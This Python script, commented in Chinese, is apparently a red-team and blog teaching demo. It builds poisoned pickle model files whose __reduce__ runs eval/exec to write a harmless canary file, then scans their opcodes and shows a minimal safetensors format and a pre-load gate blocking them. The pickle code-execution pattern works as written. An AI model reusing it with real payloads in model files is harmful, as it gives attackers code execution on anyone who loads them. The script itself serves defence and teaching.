"""
场景十攻击/审计端：恶意 .pkl 操作码取证 + 最小 Safetensors 防御闭环

流程（全部标准库手写，零第三方依赖）：
  1. 在隔离沙箱构造含无害验证指令的恶意 .pkl（自定义类 __reduce__ -> builtins.exec），
     在 pickle.load 瞬间写出 canary_loaded.txt（模拟「从非官方渠道下载开源模型并加载」）。
  2. 用 pickletools.genops 解析操作码流，定位 GLOBAL/STACK_GLOBAL/REDUCE/BUILD/INST 等危险 opcode
     与 __reduce__ 引用的模块.函数，产出 ModelScan 风格报告 logs/modelscan_report.json + .md。
  3. 实现最小 Safetensors 写入/读取器（struct+json，仅内存拷贝、绝不执行代码），
     把同一组权重迁移为 .safetensors；并在加载流水线加入前置静态扫描 gate，
     产出 logs/defense_report.json + .md。
  4. 真实拉起 server.py（:8010）经 HTTP 验证：none 触发 canary，
     safetensors / gate 均不产生 canary；记录 logs/attack_requests.jsonl。

全部 canary 文本与权重均为虚构占位数据，仅用于本人授权红队演练与博客教学。
"""

import json
import os
import pickle
import struct
import subprocess
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime
from pathlib import Path

from server import (
    BASE, CANARY, CANARY_TEXT, LOG_DIR, MODELS, PORT,
    load_safetensors, save_safetensors, scan_pickle_bytes, sha256_bytes,
)

PY = sys.executable
TARGET_BASE = os.environ.get("TARGET_BASE", f"http://127.0.0.1:{PORT}")
REQ_LOG = LOG_DIR / "attack_requests.jsonl"
BENIGN_WEIGHTS = {
    "layer1.weight": {"dtype": "F32", "shape": [2, 3],
                      "data": b"".join(struct.pack("<f", v) for v in (0.1, 0.2, 0.3, -0.4, 0.5, 0.6))},
    "layer1.bias": {"dtype": "F32", "shape": [2],
                    "data": b"".join(struct.pack("<f", v) for v in (0.01, -0.02))},
}

# 无害验证表达式：仅创建一个虚构 canary 标记文件，不做任何真实破坏；
# 逗号表达式的第二项返回一个可用于 BUILD 的普通实例（使反序列化完整成功）。
PAYLOAD_EXPR = (
    "(__import__('pathlib').Path('canary_loaded.txt')"
    ".write_text('" + CANARY_TEXT + "\\n', encoding='utf-8'), "
    "type('LoadedWeights', (), {})())[1]"
)


class MaliciousModel:
    """模拟被投毒的开源模型文件：__reduce__ 在反序列化时调用 builtins.eval。"""

    def __init__(self):
        self.weights = BENIGN_WEIGHTS
        self.vendor = "unofficial-mirror-demo"

    def __reduce__(self):
        # 3 元组 -> pickle 生成 GLOBAL + REDUCE + BUILD（eval 返回实例供 BUILD 设置 __dict__）
        return (eval, (PAYLOAD_EXPR,), {"weights": BENIGN_WEIGHTS, "biased": True})


class MaliciousModelLegacy:
    """protocol 0 对照样本，演示老协议同样可任意代码执行。"""

    def __reduce__(self):
        return (exec, (PAYLOAD_EXPR,))


def _write_json(path: Path, obj):
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")


def _write_md(path: Path, lines):
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def _log_request(record):
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    with REQ_LOG.open("a", encoding="utf-8") as f:
        f.write(json.dumps(record, ensure_ascii=False) + "\n")


def _clear_canary():
    """尽力删除 canary；删除被拒（沙箱/回收站不可用）时降级为截断清空。

    判断「是否触发」一律用 _canary_fired()（存在且内容匹配），截断后的空文件
    不会被误判为触发，保证两种环境下取证语义一致。
    """
    try:
        if CANARY.exists():
            CANARY.unlink()
    except OSError:
        try:
            with CANARY.open("w", encoding="utf-8"):
                pass
        except OSError:
            pass


def _canary_fired():
    if not CANARY.exists():
        return False
    try:
        return CANARY.read_text(encoding="utf-8").strip() == CANARY_TEXT
    except OSError:
        return False


def _http_post(path: str, payload: dict) -> tuple[int, dict]:
    url = TARGET_BASE.rstrip("/") + path
    req = urllib.request.Request(
        url,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode("utf-8"))


def _http_get(path: str) -> tuple[int, dict]:
    url = TARGET_BASE.rstrip("/") + path
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    with opener.open(url, timeout=10) as resp:
        return resp.status, json.loads(resp.read().decode("utf-8"))


def _start_server():
    env = os.environ.copy()
    env["PORT"] = str(PORT)
    env["DEFENSE"] = "none"
    proc = subprocess.Popen(
        [PY, "-u", "server.py"],
        cwd=str(BASE),
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    for _ in range(60):
        try:
            status, _ = _http_get("/health")
            if status == 200:
                return proc
        except Exception:
            time.sleep(0.2)
    proc.terminate()
    raise RuntimeError("server failed to start on port %d" % PORT)


def build_samples():
    """构造恶意 .pkl 样本与良性 .safetensors 权重文件。"""
    MODELS.mkdir(parents=True, exist_ok=True)
    p_main = MODELS / "model_malicious.pkl"
    p_legacy = MODELS / "model_malicious_p0.pkl"
    p_safe = MODELS / "model_safe.safetensors"

    with p_main.open("wb") as f:
        pickle.dump(MaliciousModel(), f, protocol=2)
    with p_legacy.open("wb") as f:
        pickle.dump(MaliciousModelLegacy(), f, protocol=0)
    st_meta = save_safetensors(p_safe, BENIGN_WEIGHTS)
    return p_main, p_legacy, p_safe, st_meta


def main():
    os.chdir(BASE)
    # 清空旧运行日志，保证每次取证干净可复现
    for p in (REQ_LOG, LOG_DIR / "server_requests.jsonl"):
        if p.exists():
            # truncate instead of unlink (sandbox-safe)
            with p.open("w", encoding="utf-8"):
                pass
    _clear_canary()
    p_main, p_legacy, p_safe, st_meta = build_samples()
    main_data = p_main.read_bytes()
    legacy_data = p_legacy.read_bytes()

    # ---------- 1. 本地直接加载恶意 .pkl，证明反序列化瞬间触发 RCE ----------
    canary_before = _canary_fired()
    _clear_canary()
    loaded_obj = pickle.loads(main_data)
    canary_after = _canary_fired()
    canary_text = CANARY.read_text(encoding="utf-8").strip() if canary_after else None
    local_rce = {
        "stage": "local_pickle_load",
        "file": p_main.name,
        "canary_before": canary_before,
        "canary_after": canary_after,
        "canary_text": canary_text,
        "object_type": type(loaded_obj).__name__,
        "verdict": "CONFIRMED_RCE" if (canary_after and canary_text == CANARY_TEXT) else "NOT_TRIGGERED",
        "timestamp": datetime.now().isoformat(timespec="seconds"),
    }

    # ---------- 2. ModelScan 风格静态操作码扫描 ----------
    scan_main = scan_pickle_bytes(main_data, p_main.name)
    scan_legacy = scan_pickle_bytes(legacy_data, p_legacy.name)
    all_dangerous_types = sorted(set(scan_main["dangerous_opcode_types"]) | set(scan_legacy["dangerous_opcode_types"]))
    modelscan_report = {
        "tool": "stdlib-pickletools-scanner (ModelScan-style, zero dependency)",
        "scanned_at": datetime.now().isoformat(timespec="seconds"),
        "summary": {
            "files_scanned": 2,
            "infected_files": 2,
            "total_findings": len(scan_main["dangerous_opcodes"]) + len(scan_legacy["dangerous_opcodes"]),
            "main_sample_dangerous_opcode_types": scan_main["dangerous_opcode_types"],
            "main_sample_dangerous_opcode_type_count": scan_main["dangerous_opcode_type_count"],
            "all_samples_dangerous_opcode_types": all_dangerous_types,
            "all_samples_dangerous_opcode_type_count": len(all_dangerous_types),
            "local_rce_verdict": local_rce["verdict"],
            "compliance_note": "Real Protect AI ModelScan results are Suspected / To Verify (see README section 6).",
        },
        "local_rce": local_rce,
        "files": [scan_main, scan_legacy],
    }
    _write_json(LOG_DIR / "modelscan_report.json", modelscan_report)

    md = [
        "# 场景10 ModelScan 风格报告（纯 stdlib pickletools，2026-12-25）",
        "",
        "> 本报告由 `pickletools.genops` 真实解析生成；真实 Protect AI ModelScan 结果属 Suspected / To Verify。",
        "",
        "## 摘要",
        f"- 扫描文件数：2（恶意样本 2，感染 2）",
        f"- 主样本 `{p_main.name}`：总 opcode {scan_main['total_opcodes']}，"
        f"危险 opcode 类型 **{scan_main['dangerous_opcode_type_count']}** 类 "
        f"({', '.join(scan_main['dangerous_opcode_types'])})，危险 opcode 实例 {scan_main['dangerous_opcode_count']} 处",
        f"- 对照样本 `{p_legacy.name}`（protocol 0）：危险 opcode 类型 "
        f"**{scan_legacy['dangerous_opcode_type_count']}** 类 ({', '.join(scan_legacy['dangerous_opcode_types'])})",
        f"- 跨样本去重危险 opcode 类型总数：**{len(all_dangerous_types)}** ({', '.join(all_dangerous_types)})",
        f"- `__reduce__` 引用（`global_refs`）：`{', '.join(scan_main['global_refs'])}`；"
        f"高风险引用：`{', '.join(scan_main['high_risk_refs'])}`",
        f"- 本地 `pickle.loads` 实测：canary_before={canary_before} -> canary_after={canary_after}，"
        f"canary 文本 `{canary_text}`，判定 **{local_rce['verdict']}**",
        "",
        "## 逐文件发现",
    ]
    for scan in (scan_main, scan_legacy):
        md += [
            "",
            f"### `{scan['file']}`（severity={scan['severity']}, sha256={scan['sha256'][:16]}...）",
            "| # | opcode | arg | pos |",
            "|---|---|---|---|",
        ]
        for i, d in enumerate(scan["dangerous_opcodes"], 1):
            md.append(f"| {i} | `{d['name']}` | `{d['arg']}` | {d['pos']} |")
    _write_md(LOG_DIR / "modelscan_report.md", md)

    # ---------- 3. 最小 Safetensors 迁移 + 静态 gate 验证（本地） ----------
    _clear_canary()
    st_tensors = load_safetensors(p_safe)
    st_canary = _canary_fired()
    st_check = {
        "action": "migrate_and_load_safetensors",
        "file": p_safe.name,
        "header_bytes": st_meta["header_bytes"],
        "data_bytes": st_meta["data_bytes"],
        "tensor_count": len(st_tensors),
        "tensors": {k: {"dtype": v["dtype"], "shape": v["shape"], "bytes": len(v["data"])} for k, v in st_tensors.items()},
        "execution": "memory copy only (struct+json, no pickle/exec/eval)",
        "canary_after": st_canary,
        "defense_ok": not st_canary,
        "timestamp": datetime.now().isoformat(timespec="seconds"),
    }
    gate_on_malicious = scan_pickle_bytes(main_data, p_main.name)
    _clear_canary()
    gate_local = {
        "action": "pre_load_static_gate",
        "file": p_main.name,
        "dangerous_opcode_types": gate_on_malicious["dangerous_opcode_types"],
        "blocked": gate_on_malicious["blocked"],
        "canary_after": _canary_fired(),
        "defense_ok": gate_on_malicious["blocked"] and not _canary_fired(),
        "timestamp": datetime.now().isoformat(timespec="seconds"),
    }

    # ---------- 4. 起 server.py（:8010）做真实 HTTP 加载验证 ----------
    _clear_canary()
    proc = _start_server()
    http_results = []
    try:
        status, health = _http_get("/health")
        http_results.append({"method": "GET", "path": "/health", "status": status, "body": health})

        cases = [
            ("vuln_pickle_http_rce", {"model_file": p_main.name, "defense": "none"},
             lambda s, b: s == 200 and b.get("canary_after") is True and b.get("canary_text") == CANARY_TEXT),
            ("safetensors_load", {"model_file": p_safe.name, "defense": "safetensors"},
             lambda s, b: s == 200 and b.get("loaded") is True and b.get("canary_after") is False),
            ("safetensors_policy_rejects_pkl", {"model_file": p_main.name, "defense": "safetensors"},
             lambda s, b: s == 400 and b.get("blocked") is True and b.get("canary_after") is False),
            ("gate_rejects_malicious_pkl", {"model_file": p_main.name, "defense": "gate"},
             lambda s, b: s == 400 and b.get("blocked") is True and b.get("canary_after") is False),
            ("gate_allows_safetensors", {"model_file": p_safe.name, "defense": "gate"},
             lambda s, b: s == 200 and b.get("loaded") is True and b.get("canary_after") is False),
        ]
        for label, payload, check in cases:
            _clear_canary()
            status, body = _http_post("/api/load_model", payload)
            ok = check(status, body)
            rec = {
                "case": label,
                "method": "POST",
                "path": "/api/load_model",
                "request": payload,
                "status": status,
                "canary_after": body.get("canary_after"),
                "canary_text": body.get("canary_text"),
                "blocked": body.get("blocked"),
                "expected_ok": ok,
                "sha256": body.get("sha256"),
                "timestamp": datetime.now().isoformat(timespec="seconds"),
            }
            http_results.append(rec)
            _log_request(rec)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()

    _clear_canary()
    http_map = {r.get("case"): r for r in http_results}
    defense_report = {
        "tool": "stdlib-min-safetensors + pre-load opcode gate (zero dependency)",
        "generated_at": datetime.now().isoformat(timespec="seconds"),
        "summary": {
            "malicious_pkl_rce_confirmed": local_rce["verdict"] == "CONFIRMED_RCE"
            and http_map.get("vuln_pickle_http_rce", {}).get("expected_ok") is True,
            "safetensors_canary_generated": st_canary,
            "safetensors_defense_effective": st_check["defense_ok"]
            and http_map.get("safetensors_load", {}).get("expected_ok") is True,
            "gate_defense_effective": gate_local["defense_ok"]
            and http_map.get("gate_rejects_malicious_pkl", {}).get("expected_ok") is True,
            "http_cases_total": len(cases),
            "http_cases_passed": sum(1 for r in http_results if r.get("expected_ok") is True),
        },
        "local_safetensors": st_check,
        "local_gate": gate_local,
        "http_cases": http_results,
        "compliance_note": "Real Hugging Face safe_serialization=True / Safetensors / ModelScan results are Suspected / To Verify.",
    }
    _write_json(LOG_DIR / "defense_report.json", defense_report)

    s = defense_report["summary"]
    dmd = [
        "# 场景10 防御闭环报告（最小 Safetensors + 前置静态扫描 gate，2026-12-25）",
        "",
        "## 摘要",
        f"- 恶意 pkl 反序列化 RCE：{'Confirmed' if s['malicious_pkl_rce_confirmed'] else '未确认'}"
        f"（本地 + HTTP `/api/load_model` 均写出 canary `{CANARY_TEXT}`）",
        f"- 迁移为 `{p_safe.name}` 后加载：**canary 是否生成 = {s['safetensors_canary_generated']}**"
        f"（仅 struct+json 头解析 + 原始字节内存拷贝，绝不执行代码）",
        f"- 前置静态扫描 gate：命中危险 opcode 即拒绝加载，防御有效 = {s['gate_defense_effective']}",
        f"- HTTP 用例：{s['http_cases_passed']}/{s['http_cases_total']} 通过",
        "",
        "## 本地最小 Safetensors 校验",
        f"- header {st_meta['header_bytes']} 字节 + data {st_meta['data_bytes']} 字节，"
        f"张量 {st_meta['tensor_count']} 个："
        + ", ".join(f"`{k}`({v['dtype']}{v['shape']})" for k, v in st_check["tensors"].items()),
        f"- 加载后 canary_after={st_canary} -> 防御有效={st_check['defense_ok']}",
        "",
        "## 本地前置 gate 校验",
        f"- 对 `{p_main.name}` 命中危险 opcode：{', '.join(gate_local['dangerous_opcode_types'])}；"
        f"blocked={gate_local['blocked']}，canary_after={gate_local['canary_after']}",
        "",
        "## HTTP 实测（server.py :8010）",
        "| 用例 | 请求 | 状态码 | blocked | canary_after | 预期一致 |",
        "|---|---|---|---|---|---|",
    ]
    for r in http_results:
        dmd.append(
            f"| {r.get('case', 'GET /health')} | `{json.dumps(r.get('request', {}), ensure_ascii=False)}` "
            f"| {r['status']} | {r.get('blocked')} | {r.get('canary_after', r.get('body', {}).get('canary_exists'))} "
            f"| {r.get('expected_ok')} |"
        )
    _write_md(LOG_DIR / "defense_report.md", dmd)

    print("[SC10] main_sample dangerous opcode types:", scan_main["dangerous_opcode_type_count"],
          scan_main["dangerous_opcode_types"])
    print("[SC10] all_samples dangerous opcode types:", len(all_dangerous_types), all_dangerous_types)
    print("[SC10] local RCE:", local_rce["verdict"], "canary=", canary_text)
    print("[SC10] safetensors canary generated:", s["safetensors_canary_generated"])
    print("[SC10] HTTP cases passed:", s["http_cases_passed"], "/", s["http_cases_total"])
    print("[SC10] evidence: logs/modelscan_report.json, logs/defense_report.json, logs/attack_requests.jsonl")


if __name__ == "__main__":
    main()
